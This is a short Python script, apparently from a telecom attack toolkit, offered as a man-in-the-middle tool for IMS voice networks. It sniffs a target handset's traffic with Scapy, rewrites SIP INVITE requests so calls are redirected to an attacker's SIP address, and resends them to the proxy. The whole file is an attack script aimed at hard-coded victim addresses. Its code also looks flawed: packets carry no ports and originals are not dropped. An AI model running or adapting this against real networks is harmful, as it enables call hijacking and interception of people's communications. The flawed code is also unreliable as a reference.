#!/usr/bin/env python3
"""
SIP MITM for IMS Networks
Author: Loay AbdelRazek (@sigploit)
"""

from scapy.all import *
from scapy.layers.inet import IP, UDP
from scapy.contrib.sip import SIP, SIPRequest, SIPResponse

class SIPMITM:
    def __init__(self, sip_proxy_ip, victim_ip):
        self.sip_proxy_ip = sip_proxy_ip
        self.victim_ip = victim_ip

    def start_mitm(self):
        """Intercept and modify SIP messages."""
        print(f"[*] Starting SIP MITM between {self.victim_ip} and {self.sip_proxy_ip}")
        sniff(
            filter=f"udp and host {self.victim_ip}",
            prn=self.modify_sip,
            store=0
        )

    def modify_sip(self, pkt):
        """Modify SIP packets in transit."""
        if pkt.haslayer(SIP):
            sip = pkt[SIP]
            if sip.haslayer(SIPRequest):
                # Redirect calls to attacker's SIP URI
                if sip.Method == b"INVITE":
                    new_sip = sip.copy()
                    new_sip.To = b"sip:attacker@ims"
                    send(IP(dst=self.sip_proxy_ip)/UDP()/new_sip)
                    print(f"[+] Redirected call from {sip.From} to attacker")

            elif sip.haslayer(SIPResponse):
                # Log 200 OK responses
                if sip.StatusCode == b"200":
                    print(f"[+] Call established: {sip.To}")

if __name__ == "__main__":
    mitm = SIPMITM(
        sip_proxy_ip="192.168.88.4",  # IMS P-CSCF
        victim_ip="192.168.88.5"       # Target UE
    )
    mitm.start_mitm()
